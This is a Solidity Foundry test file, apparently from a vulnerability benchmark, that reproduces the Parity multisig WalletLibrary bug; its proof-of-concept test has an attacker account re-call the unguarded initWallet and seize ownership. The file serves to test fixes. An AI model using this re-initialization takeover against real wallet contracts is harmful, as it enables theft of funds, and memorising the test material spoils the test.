// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../js/src/contracts/snippets/enhanced-wallet.sol";

// Reproduces the Parity multisig WalletLibrary bug: the "constructor" functions
// initWallet / initMultiowned / initDaylimit carry no initialization guard, so
// anyone can re-call initWallet on an already-initialized library and overwrite
// the owner set, seizing full control.
contract ParityInitTest is Test {
    WalletLibrary lib;

    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    address attacker = address(0xBAD);

    function setUp() public {
        lib = new WalletLibrary();

        // Legitimate one-time initialization: alice and bob (plus the deployer)
        // are the owners, two confirmations required.
        address[] memory owners = new address[](2);
        owners[0] = alice;
        owners[1] = bob;
        lib.initWallet(owners, 2, 1 ether);
    }

    // Non-proof: the legitimate owner set took effect (true on vulnerable and fixed,
    // since the first initialization is allowed on both).
    function testLegitOwnerRecognized() public {
        assertTrue(lib.isOwner(alice));
    }

    // Non-proof: before any attack the attacker is not an owner (true on both versions).
    function testAttackerNotOwnerInitially() public {
        assertTrue(!lib.isOwner(attacker));
    }

    // PROOF: an arbitrary account re-calls initWallet on the already-initialized
    // library, passing an empty owner list, which makes msg.sender (the attacker)
    // the sole owner. On the vulnerable code this succeeds and the attacker becomes
    // an owner. On the fixed code the re-initialization is rejected, the attacker
    // never becomes an owner, and this assertion fails.
    function testAttackerReinitSeizesOwnership() public {
        address[] memory none = new address[](0);

        vm.prank(attacker);
        lib.initWallet(none, 1, 500 ether);

        assertTrue(lib.isOwner(attacker));
    }
}
